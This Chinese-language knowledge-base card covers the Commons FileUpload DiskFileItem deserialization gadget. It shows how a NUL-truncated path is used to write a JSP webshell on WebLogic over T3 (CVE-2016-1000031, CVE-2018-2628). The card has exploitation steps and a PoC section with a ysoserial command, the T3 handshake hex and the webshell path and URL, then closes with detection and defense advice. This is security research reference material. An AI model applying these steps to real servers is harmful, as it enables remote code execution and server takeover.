---
id: web-java-deserialization-commons-fileupload-diskfileitem-nullbyte-arbitrary-file-write
title: Commons FileUpload DiskFileItem 反序列化用 \u0000 截断 tempDir 写任意文件：WebLogic T3 投递 FileUpload1 落地 JSP webshell
type: scenario
domain: web
path: web/java/deserialization
technique: commons-fileupload-diskfileitem-nullbyte-filewrite
tags:
- java
- deserialization
- gadget
- commons-fileupload
- diskfileitem
- null-byte
- arbitrary-file-write
- weblogic
- t3
- jsp
cve:
- CVE-2016-1000031
- CVE-2018-2628
affected_versions: WebLogic 10.3.6.0 / 12.1.3.0 / 12.2.1.2 / 12.2.1.3（原文 CVE-2018-2628 影响版本）；Apache Commons FileUpload < 1.3.3（原文）；JDK 1.6（原文测试环境，无空字符保护）
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V992
  verified_at: '2026-11-21T18:18:44+08:00'
  notes: 已对照原文与图14-29逐环核对 FileUpload1 gadget：writeOld→writePre131 将路径拼接 NUL 后 makePayload（图15-19），DiskFileItem.writeObject 在 dfos.isInMemory 时 cachedContent=get()（图20/22），readObject 无条件 getOutputStream→dfos 为 null→getTempFile 用 repository 与随机 upload_xxx.tmp 拼接（图25-27），图28 实证 tempDir 末尾为 NUL、tempFileName 随机、最终落在 wlscmd.jsp；空字节截断写文件的机制与原文一致。受原文明确影响版本已保留并逐字核对：WebLogic 10.3.6.0/12.1.3.0/12.2.1.2/12.2.1.3、Commons FileUpload < 1.3.3、JDK 1.6（测试环境）。修正两处：writePre131 括注去掉无依据的 JDK 1.3.1 说法改为原文的老 JDK/JDK1.6；PoC 中误写的六参数 exp.py 调用改为 k8 脚本实际的 python exp.py 目标IP 目标端口 两参数用法。dedup 仅命中自身，与 JRMP 绕过/T3 基础卡非同链。
url: /docs/web/java/deserialization/web-java-deserialization-commons-fileupload-diskfileitem-nullbyte-arbitrary-file-write/
draft: false
kb_aliases:
- FileUpload1 gadget
- DiskFileItem readObject 任意文件写
- writeOld 写文件
- \u0000 空字符截断路径
- CVE-2016-1000031
- WebLogic T3 FileUpload 利用
- ysoserial FileUpload1
---

## 一句话结论

Apache Commons FileUpload 1.3.3 之前的 `DiskFileItem` 可被当作 Java 反序列化 gadget：序列化时 `writeObject` 若 `dfos.isInMemory()` 为真，会把小文件内容取到 `cachedContent` 字段一起序列化；目标端 `readObject` 时 `getOutputStream() → getTempFile()` 用攻击者可控的 `repository`（tempDir）与随机文件名 `new File(tempDir, fileName)` 打开输出流，若 tempDir 中埋有 `\u0000`，JDK 1.6（空字符无保护）会把路径截断在 NUL 处，最终把 `cachedContent`（JSP webshell）写到攻击者指定的任意路径。把它投递到 WebLogic T3 反序列化点（如 CVE-2018-2628 的 `InboundMsgAbbrev.readObject`）即可写 JSP 上线。

## 原理

- **序列化侧（构造 payload）**：`DiskFileItem.writeObject()` 中 `if (dfos.isInMemory()) { cachedContent = get(); } else { cachedContent = null; dfosFile = dfos.getFile(); }`，随后 `defaultWriteObject()` 序列化字段。小文件内容留在内存时，`cachedContent` 就是恶意内容字节（原文 shell 字符串），`repository`（File 对象，反序列化后作为 tempDir）与其它字段一并进入序列化流。
- **反序列化侧（触发写文件）**：`DiskFileItem.readObject()` 先 `defaultReadObject()`，再 `OutputStream output = this.getOutputStream()`；`getOutputStream()` 见 `dfos == null` 时 `File outputFile = this.getTempFile(); this.dfos = new DeferredFileOutputStream(sizeThreshold, outputFile)`；`getTempFile()` 中 `File tempDir = this.repository`，文件名是随机生成的 `upload_<UID>_<id>.tmp`，最终 `new File(tempDir, fileName)`。
- **\u0000 截断为什么成立**：`new File(tempDir, fileName)` 拼出 `tempDir + "/" + 随机名` 的路径字符串；当 `tempDir`（即攻击者序列化的 `repository`）在目标路径之后带 `\u0000` 时，JDK 1.6 下底层文件打开按 C 字符串处理、在 NUL 处截断，拼接在后面的 "/upload_xxx.tmp" 全部被忽略，文件实际落在 `tempDir` 中 NUL 之前的部分——原文实例把它设为 `servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/wlscmd.jsp`，随机文件名因此"不可控但无影响"。
- **内容写入**：`readObject` 继续判断 `if (this.cachedContent != null) { output.write(this.cachedContent); }`，把序列化时带上的 shell 字节写进该文件，`output.close()` 后文件即为完整的 JSP webshell。
- **ysoserial FileUpload1 参数**：`FileUpload1` 的 command 以 `;` 分割三段——行为、路径、内容；`writeOld` 走 `writePre131`（老 JDK 写路径，原文以 JDK1.6 演示）把路径与截断符号 `\0` 拼接后 `makePayload`，构造 `repository`、`fileName`、`DeferredFileOutputStream` 与 `cachedContent`，最终得到可序列化的 `DiskFileItem`。
- **为什么能进 WebLogic T3**：CVE-2018-2628 的反序列化入口在 `weblogic.rjvm.InboundMsgAbbrev.readObject → ServerChannelInputStream.readObject`，其 `resolveClass` 黑名单只覆盖 commons-collections、xalan 等 gadget；WebLogic 自带 `commons-fileupload.jar`，`DiskFileItem` 不在黑名单，于是 FileUpload1 对象可正常反序列化并触发写文件。相比同 CVE 的 JRMP/Activator 二次反序列化路线，本链条更短、直接落地文件；条件是不受 JDK 1.7+ 对 NUL 路径的检查影响（原文测试环境 JDK1.6）。

## 触发条件

- 存在 Java 原生反序列化入口且没有对 `org.apache.commons.fileupload.disk.DiskFileItem` 做类过滤（原文为 WebLogic CVE-2018-2628 T3 入口，黑名单未覆盖该类）。
- 目标 classpath 含 Apache Commons FileUpload < 1.3.3（WebLogic 自带 commons-fileupload.jar，原文实测 Weblogic 10.3.6.0）。
- 运行在 JDK 1.6 等对文件路径 NUL 无保护的版本；JDK 1.7+ 对路径中的 NUL 更严格，需要在目标环境验证。
- 目标进程对写入路径有权限，且路径可写（如 WebLogic 的 `servers/AdminServer/tmp/_WL_internal/bea_wls_internal/.../war/` 目录）；Web 容器能从该目录解析 JSP。
- 需要能向反序列化入口发送字节流（T3 端口 7001 可达、握手成功）。

## 利用步骤

1. 确认反序列化入口与 classpath：WebLogic T3 端口可达；确认存在 commons-fileupload 且版本 < 1.3.3（原文 Weblogic 10.3.6.0、JDK1.6）。
2. 生成 payload：`java -jar ysoserial.jar FileUpload1 "writeOld;test\shell.jsp;rai4over"`（`writeOld` 对应老 JDK 写操作、第二段为写入路径、第三段为写入内容；实际利用时用 `\u0000` 截断与目标绝对/相对路径，内容换成 JSP 马）。
3. 通过 T3 投递：T3 握手（`74332031322e322e310a41533a3235350a484c3a31390a4d533a31303030303030300a0a`）后按 k8 脚本构造 `build_t3_request_object` + `send_payload_objdata`，把序列化流拼进 T3 请求（`fe010000` + `aced0005...`）。
4. 反序列化触发 DiskFileItem.readObject → 在 `repository` 指定路径写出 JSP 内容；原文目标路径为 `servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/wlscmd.jsp`。
5. 访问 `http://target:7001/bea_wls_internal/wlscmd.jsp`，用 webshell 客户端连接执行命令。

## PoC

```text
# 1) 生成 FileUpload1 序列化 payload（原文）
java -jar ysoserial.jar FileUpload1 "writeOld;test\shell.jsp;rai4over"

# 2) T3 投递要点（原文 k8 脚本）
握手：74332031322e322e310a41533a3235350a484c3a31390a4d533a31303030303030300a0a
请求体：长度前缀 + fe010000 + aced0005...（序列化流嵌在 T3 包装内）
目标：python exp.py <目标IP> <目标端口>（k8 脚本内置 DiskFileItem 序列化 payload，__main__ 仅接受目标 IP/端口两个参数）

# 3) 写入结果（原文调试）
tempDir  = servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/wlscmd.jsp\u0000...
fileName = upload_<随机>.tmp
最终文件 = servers/.../war/wlscmd.jsp
访问：http://target:7001/bea_wls_internal/wlscmd.jsp
```

说明：原文在 vulhub CVE-2018-2628 + JDK1.6 环境逐步调试了 `writeObject`、`getOutputStream`、`getTempFile`、`readObject` 与 NUL 截断变量（图14-29），未附最终 shell 访问截图；PoC 未在本库复跑。

## 变体与关联

- 同 CVE 的另一条链：T3 投递 `RemoteObjectInvocationHandler+UnicastRef`（或 Activator 代理绕过 Registry 过滤）回连 JRMPListener 二次反序列化，见 [[web-java-component-weblogic-cve-2017-3248-jrmpclient-deserialization]]、[[web-java-component-weblogic-cve-2018-2628-resolveproxyclass-bypass]]；本卡是 FileUpload1 直接写文件，不需出网回连。
- 投递基础设施：T3 握手与 `fe010000`+`aced0005` 序列化流拼接见 [[web-java-component-weblogic-t3-deserialization-cve-2015-4852]]。
- ysoserial FileUpload1 行为变体：`write`（1.3.1+ 路径）、`writeB64`/`writeOldB64`（内容 base64）、`copyAndDelete`；`writeOld` 对应老 JDK 的空字符截断路径。
- 同类「反序列化 gadget 写文件」：AspectJWeaver StoreableCachingMap 文件写链见 [[web-java-deser-aspectjweaver-bave-lazymap-storeablecachingmap-file-write]]。
- 边界：commons-fileupload >= 1.3.3 修复 NUL 文件名问题；JDK 1.7+ 对 NUL 路径的拒绝会使其失效；WebLogic 补丁（2018 年 4 月 CPU）与序列化类过滤（后续 `WebLogicFilterConfig` 把更多包加入黑名单）可阻断；目标目录不可写或容器不解析该路径时需换写入路径。

## 检测与防御

- 检测：T3 请求流中出现 `org.apache.commons.fileupload.disk.DiskFileItem` 类描述符、`cachedContent` 字段与异常 `\u0000` 字节；WebLogic 临时目录/`bea_wls_internal` 下出现非预期 `.jsp`；上传目录新增 JSP 与随后访问。
- 防御：升级 Apache Commons FileUpload >= 1.3.3、JDK 1.7+ 并打 WebLogic CPU 补丁；在反序列化入口启用类白名单/黑名单（禁止 `DiskFileItem` 等非业务类），或全局 `ObjectInputFilter`；T3 仅对内网可信来源开放或改用 IIOP/关闭 T3；Web 目录禁止写入 JSP；文件系统监控临时目录新增脚本文件。
